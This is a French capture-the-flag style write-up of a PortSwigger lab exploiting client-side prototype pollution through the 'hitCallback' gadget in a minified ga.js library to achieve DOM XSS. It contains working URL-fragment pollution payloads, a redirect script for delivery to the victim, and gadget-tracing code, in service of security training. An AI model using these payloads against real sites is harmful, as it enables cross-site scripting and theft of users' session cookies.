---
icon: code-branch
---

# Prototype pollution côté client dans des bibliothèques tierces

### Client-side prototype pollution in third-party libraries

{% embed url="https://portswigger.net/web-security/prototype-pollution/client-side/lab-prototype-pollution-client-side-prototype-pollution-in-third-party-libraries" %}

#### Contexte du laboratoire

Ce laboratoire est vulnérable à une **DOM XSS via une prototype pollution côté client**.\
La particularité ici est que le **gadget vulnérable se trouve dans une bibliothèque JavaScript tierce**, dont le code est **minifié**, ce qui rend l’analyse manuelle plus complexe.

Le laboratoire s’inspire de vulnérabilités réelles mises en évidence par **PortSwigger Research**, notamment dans l’article _Widespread prototype pollution gadgets_ de **Gareth Heyes**.

Objectif final :\
**Exécuter `alert(document.cookie)` dans le navigateur de la victime**, en utilisant le serveur d’exploit fourni.

### Approche recommandée : attaque automatique avec DOM Invader

#### Activation de DOM Invader

1. Ouvrir le navigateur intégré à **Burp Suite**.

<figure><img src="../../.gitbook/assets/image (91).png" alt=""><figcaption></figcaption></figure>

* Vérifier que l’extension **DOM Invader** est active.

<figure><img src="../../.gitbook/assets/image (92).png" alt=""><figcaption></figcaption></figure>

Activer :

* **DOM Invader is ON**
* **Attack type : Prototype Pollution**

<figure><img src="../../.gitbook/assets/image (93).png" alt=""><figcaption></figcaption></figure>

#### Identification de la source vulnérable

* Dans l’onglet **DOM Invader**, une **source de prototype pollution** est automatiquement détectée.
* DOM Invader indique que la pollution est possible via le **fragment URL (`#`)**, et non via les paramètres classiques (`?`).

<figure><img src="../../.gitbook/assets/image (94).png" alt=""><figcaption></figcaption></figure>

#### Recherche automatique de gadgets

1. Lancer **Scan for gadgets** depuis DOM Invader.

<figure><img src="../../.gitbook/assets/image (95).png" alt=""><figcaption></figcaption></figure>

Un gadget exploitable est identifié dans une bibliothèque tierce.

En cliquant sur **Exploit**, DOM Invader confirme l’exécution avec un `alert(1)`.

<figure><img src="../../.gitbook/assets/image (97).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/image (96).png" alt=""><figcaption></figcaption></figure>

#### Payload final (document.cookie)

Payload identifié par DOM Invader :

```javascript
#constructor[prototype][hitCallback]=alert%28document.cookie%29
```

Ce payload déclenche bien l’alerte contenant les cookies

<figure><img src="../../.gitbook/assets/image (98).png" alt=""><figcaption></figcaption></figure>

#### Livraison de l’exploit à la victime

À l’aide du **serveur d’exploit**, on envoie le code suivant :

```javascript
<script>
    window.location.href = 'https://0aab001004b09f5780ab035a00c40034.web-security-academy.net/#constructor[prototype][hitCallback]=alert%28document.cookie%29';
</script>
```

Lorsque la victime charge la page, le JavaScript est exécuté dans son navigateur

### Approche manuelle (analyse approfondie)

#### Tentatives de pollution classiques (échec)

Les payloads suivants **ne fonctionnent pas** :

```bash
/?__proto__[foo]=bar
/?__proto__.foo=bar
```

Résultat

```javascript
console.log({}.foo); // undefined
```

<figure><img src="../../.gitbook/assets/image (99).png" alt=""><figcaption></figcaption></figure>

#### Pollution via le fragment URL (succès)

En revanche, la pollution **fonctionne avec `#`** :

```javascript
#__proto__[foo]=bar
#__proto__.foo=bar
```

Cela indique que la source vulnérable consomme le fragment de l’URL

<figure><img src="../../.gitbook/assets/image (100).png" alt="" width="563"><figcaption></figcaption></figure>

#### Analyse de la bibliothèque tierce

* Un fichier volumineux est chargé :

/resources/js/ga.js

Environ 3000 lignes, code minifié.

* Ce fichier contient un callback nommé hitCallback, utilisé sans vérification stricte.

<figure><img src="../../.gitbook/assets/image (101).png" alt=""><figcaption></figcaption></figure>

### Identification manuelle du gadget

#### Technique de traçage avec `Object.defineProperty`

Pour repérer les propriétés lues sur `Object.prototype`, on injecte :

```javascript
Object.defineProperty(Object.prototype, 'YOUR-PROPERTY', {
    get() {
        console.trace();
        return 'polluted';
    }
})
```

#### Mise en pause de l’exécution JavaScript

<figure><img src="../../.gitbook/assets/image (102).png" alt=""><figcaption></figcaption></figure>

En interceptant la réponse HTML, on injecte :

```javascript
<script>
    debugger;
</script>
```

<figure><img src="../../.gitbook/assets/image (103).png" alt=""><figcaption></figcaption></figure>

Le navigateur s’arrête sur **“paused on debugger statement”**, ce qui permet d’analyser la pile d’appels.

<figure><img src="../../.gitbook/assets/image (104).png" alt=""><figcaption></figcaption></figure>

#### Test de propriétés candidates

Exemple avec une propriété non exploitable

```javascript
Object.defineProperty(Object.prototype, 'anonymizeIp', {
    get() {
        console.trace();
        return 'polluted';
    }
})
```

Aucune trace intéressante.

<figure><img src="../../.gitbook/assets/image (106).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/image (105).png" alt=""><figcaption></figcaption></figure>

#### Découverte du gadget valide : `hitCallback`

```javascript
Object.defineProperty(Object.prototype, 'hitCallback', {
    get() {
        console.trace();
        return 'polluted';
    }
})
```

Résultat :

* `console.trace()` révèle une chaîne d’appels provenant de `ga.js`
* La propriété est bien **lue et exécutée comme fonction**

Ce comportement confirme que `hitCallback` est invoqué comme callback JavaScript

```javascript
console.trace() debugger eval code:3:17
    get debugger eval code:3
    get https://0a9e003f03d2b03382d533e900f50079.web-security-academy.net/resources/js/ga.js:19
    Vc https://0a9e003f03d2b03382d533e900f50079.web-security-academy.net/resources/js/ga.js:21
    j https://0a9e003f03d2b03382d533e900f50079.web-security-academy.net/resources/js/ga.js:19
    Fa https://0a9e003f03d2b03382d533e900f50079.web-security-academy.net/resources/js/ga.js:63
    b https://0a9e003f03d2b03382d533e900f50079.web-security-academy.net/resources/js/ga.js:19
    O https://0a9e003f03d2b03382d533e900f50079.web-security-academy.net/resources/js/ga.js:36
    push https://0a9e003f03d2b03382d533e900f50079.web-security-academy.net/resources/js/ga.js:33
    b https://0a9e003f03d2b03382d533e900f50079.web-security-academy.net/resources/js/ga.js:19
    <anonymous> https://0a9e003f03d2b03382d533e900f50079.web-security-academy.net/resources/js/ga.js:84
    Fe https://0a9e003f03d2b03382d533e900f50079.web-security-academy.net/resources/js/ga.js:84
    <anonymous> https://0a9e003f03d2b03382d533e900f50079.web-security-academy.net/resources/js/ga.js:84
    <anonymous> https://0a9e003f03d2b03382d533e900f50079.web-security-academy.net/resources/js/ga.js:84
    <anonymous> https://0a9e003f03d2b03382d533e900f50079.web-security-academy.net/resources/js/ga.js:84
```

<figure><img src="../../.gitbook/assets/image (107).png" alt=""><figcaption></figcaption></figure>

Ce comportement confirme que `hitCallback` est invoqué comme callback JavaScript

```javascript
Uncaught ReferenceError: polluted is not defined
    <anonymous> https://0a9e003f03d2b03382d533e900f50079.web-security-academy.net/resources/js/ga.js:21
```

<figure><img src="../../.gitbook/assets/image (108).png" alt=""><figcaption></figcaption></figure>

* Le gadget `hitCallback` permet une **exécution JavaScript arbitraire**, menant à une **DOM XSS**.

```javascript
Zc.prototype.stopPropagation = function () {
      throw 'aborted';
    };
    var Vc = function (a) {
      var b = this;
      this.fb = 0;
      var c = a.get(tc);
      this.Ua = function () {
        0 < b.fb &&
        c &&
        (b.fb--, b.fb || c())
      };
      this.Ja = function () {
        !b.fb &&
        c &&
        setTimeout(c, 10)
      };
      a.set(uc, b, !0)
    };
```

<figure><img src="../../.gitbook/assets/image (109).png" alt=""><figcaption></figcaption></figure>
